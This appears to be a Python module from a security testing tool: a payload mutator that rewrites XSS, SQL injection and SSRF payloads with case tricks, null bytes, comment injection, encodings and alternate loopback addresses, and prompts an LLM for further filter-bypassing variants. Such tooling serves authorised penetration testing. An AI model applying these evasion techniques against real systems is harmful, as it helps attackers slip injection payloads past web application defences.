"""
Payload Mutator — AI-powered payload mutation engine.
Uses LLM to adapt payloads based on WAF responses and application behavior.
"""
import json
import re
from typing import Optional

from ..llm_provider import LLMProvider


class PayloadMutator:
    """
    Adaptive payload mutation engine.
    Uses LLM reasoning to evolve payloads past WAFs and filters.
    """

    def __init__(self, llm: Optional[LLMProvider] = None):
        self.llm = llm
        self.mutation_cache: dict[str, list[str]] = {}

    def mutate(self, original_payload: str, attack_type: str,
               waf_response: str = "", blocked_reason: str = "") -> list[str]:
        """
        Generate mutated versions of a payload.
        
        Args:
            original_payload: The payload that was blocked/filtered
            attack_type: Type of attack (xss, sqli, etc.)
            waf_response: The WAF/server response that blocked us
            blocked_reason: Why we think it was blocked
        """
        mutations = []

        # Level 1: Static mutations (fast, no LLM)
        mutations.extend(self._static_mutations(original_payload, attack_type))

        # Level 2: Encoding mutations
        mutations.extend(self._encoding_mutations(original_payload))

        # Level 3: LLM-based intelligent mutations (if available)
        if self.llm:
            llm_mutations = self._llm_mutations(
                original_payload, attack_type, waf_response, blocked_reason
            )
            mutations.extend(llm_mutations)

        # Remove duplicates and the original
        seen = {original_payload}
        unique = []
        for m in mutations:
            if m not in seen and m.strip():
                seen.add(m)
                unique.append(m)

        return unique[:20]  # Cap at 20 mutations

    def _static_mutations(self, payload: str, attack_type: str) -> list[str]:
        """Apply deterministic transformation rules."""
        mutations = []

        if attack_type == "xss":
            mutations.extend([
                payload.replace("<script>", "<ScRiPt>"),
                payload.replace("<script>", "<scr\x00ipt>"),
                payload.replace("alert", "confirm"),
                payload.replace("alert", "prompt"),
                payload.replace("<", "\\x3c").replace(">", "\\x3e"),
                payload.replace("<", "\\u003c").replace(">", "\\u003e"),
                payload.replace("script", "SCRIPT"),
                payload.replace(" ", "/**/"),
                f"/*--><{payload[1:]}" if payload.startswith("<") else payload,
            ])

        elif attack_type == "sqli":
            mutations.extend([
                payload.replace("'", "''"),
                payload.replace(" ", "/**/"),
                payload.replace(" OR ", " || "),
                payload.replace(" AND ", " && "),
                payload.replace("=", " LIKE "),
                payload.replace("UNION", "UnIoN"),
                payload.replace("SELECT", "SeLeCt"),
                payload.replace("1=1", "1<2"),
                f"/*!{payload}*/",
                payload.replace("'", "%27"),
            ])

        elif attack_type == "ssrf":
            mutations.extend([
                payload.replace("127.0.0.1", "127.1"),
                payload.replace("127.0.0.1", "0x7f000001"),
                payload.replace("127.0.0.1", "2130706433"),
                payload.replace("http://", "http://%00@"),
                payload.replace("localhost", "localtest.me"),
                payload + "%00",
                payload + "#",
            ])

        return [m for m in mutations if m != payload]

    def _encoding_mutations(self, payload: str) -> list[str]:
        """Apply various encoding transformations."""
        mutations = []

        # URL encoding
        import urllib.parse
        mutations.append(urllib.parse.quote(payload))
        mutations.append(urllib.parse.quote(urllib.parse.quote(payload)))  # Double encode

        # HTML entity encoding
        html_encoded = payload.replace("<", "&lt;").replace(">", "&gt;")
        mutations.append(html_encoded)

        # Unicode encoding
        unicode_encoded = "".join(f"\\u{ord(c):04x}" if c in "<>\"'" else c for c in payload)
        mutations.append(unicode_encoded)

        # Base64 hint (useful for some contexts)
        import base64
        b64 = base64.b64encode(payload.encode()).decode()
        mutations.append(b64)

        # Null byte injection
        mutations.append(payload + "%00")
        mutations.append("%00" + payload)

        return mutations

    def _llm_mutations(self, payload: str, attack_type: str,
                       waf_response: str, blocked_reason: str) -> list[str]:
        """Use LLM to generate intelligent payload mutations."""
        cache_key = f"{attack_type}:{payload[:50]}"
        if cache_key in self.mutation_cache:
            return self.mutation_cache[cache_key]

        prompt = f"""You are a security testing payload mutation expert.

Original payload: {payload}
Attack type: {attack_type}
WAF response: {waf_response[:300] if waf_response else 'Unknown'}
Blocked reason: {blocked_reason or 'Unknown filter'}

Generate 5 MUTATED versions of this payload that might bypass the filter.
Consider:
- Case variations
- Encoding tricks (URL, HTML, Unicode, hex)
- Statement restructuring
- Comment injection
- Alternative syntax
- Polyglot payloads

IMPORTANT: Output ONLY the payloads, one per line. No explanations or numbering."""

        try:
            response = self.llm.generate(prompt, temperature=0.7)
            mutations = [
                line.strip().strip("- ").strip('"').strip("'")
                for line in response.strip().splitlines()
                if line.strip() and not line.strip().startswith("#")
            ]
            self.mutation_cache[cache_key] = mutations
            return mutations
        except Exception:
            return []
